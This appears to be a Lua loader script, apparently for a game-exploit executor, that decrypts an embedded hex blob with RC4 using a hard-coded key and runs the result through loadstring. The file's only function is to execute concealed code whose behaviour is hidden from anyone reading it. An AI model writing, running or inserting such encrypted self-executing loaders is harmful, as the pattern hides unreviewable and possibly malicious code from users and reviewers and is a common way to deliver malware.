--[[ ⚓ El Capitan on top ]]
local k="93e9603290fe7e1b80a9d1336a6b22012618a570b0f04867c0bf23330c491efe"
local d="d76b74f2331be3133cf94455fb0251d91a0ebcf336981765e23330a0cff2d4e819f84800ce8d9fca37b5c59a5bb6962a978a7be713f37b74f6c51a8dd6ca20a3149abe657eb0251a39b8d6c5b2c616d6f65691024816bc0996a83b3f43809a2f92ea8ef93e8cc092d8f7821a62392ece2132afaeb3f9a0665f73edca1d9bb5decb2aa80ff4c3cce20fc1cdd5d4a180b2dc5f7dc3c8feb7b09faa4f462735a97e54d4bd9e562d90a76d5d8c321acb8c57f4ca4416e31970d65b3a9a00f26607bd7268b098e819e5b352b3f5aadbd311e03b63f9eed032409986d611be0d0239f08578daf4274942114645a34734d65244412cb3df539e9e70ddd570a8b679346918f4bc882abf55680aaee45ffa2b3b76b0439e4237c77e2b039c8e37d58974a5458bcbfa7597feaf4a0be4f18b7ca88cbb7b3f1ead3612706f705bfbe406f36c9bb6ddf92820cc5f47b172b89b238293db1ae1ea5c23f39a469c979ce0144bfeeb6a772a9473ac6b0d71bc7fa9e37de6e65723be0c89ad6680ff79b0472afe206185e40ea64f827a501392e9fbe1bfde5bc9"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
